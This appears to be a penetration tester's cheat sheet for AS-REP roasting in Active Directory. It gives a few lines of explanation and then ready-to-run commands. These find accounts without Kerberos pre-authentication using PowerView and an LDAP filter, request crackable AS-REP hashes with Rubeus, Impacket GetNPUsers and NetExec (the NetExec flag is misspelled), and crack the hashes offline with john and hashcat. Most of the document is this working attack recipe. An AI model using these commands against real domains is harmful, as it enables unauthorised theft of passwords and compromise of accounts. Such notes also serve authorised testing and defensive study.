* Can be performed against users that don't have Kerberos pre-authentication enabled. 
* You send an AS_REQ request to the KDC on behalf of one of these users and receive an AS_REP response. 
    * Password can then be retrieved in a cracking attack. 
* Don't need to have a domain user account, just network access to talk to KDC/DC.
    * But you need a domain user account to enumerate accounts that are vulnerable. Otherwise you are restricted to brute forcing usernames.


# Enumeration

- PowerView:

```
Get-DomainUser -PreauthNotRequired -verbose
```
- LDAP:

```
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))
``` 

# Requesting AS_REP

## Rubeus

```
Rubeus.exe asreproast /user:<username> /nowrap
Rubeus.exe asreproast /format:hashcat /outfile:<outputfile> /user:<username>
```

## Impacket

- GetNPUsers (https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py)

```
GetNPUsers.py -request -format hashcat -outputfile <output file> -dc-ip <KDC IP> '<DOMAIN>/<username>'
```

## NetExec

```
nxc ldap <IP> -u <username> -p <password> --asrepraost <output> --kdcHost <domain name> 
``` 




# Cracking

```
john --format=krb5asrep --wordlist=<wordlist> <hashes>
hashcat -m 18200 --force -a 0 <hashes> <wordlist>
```
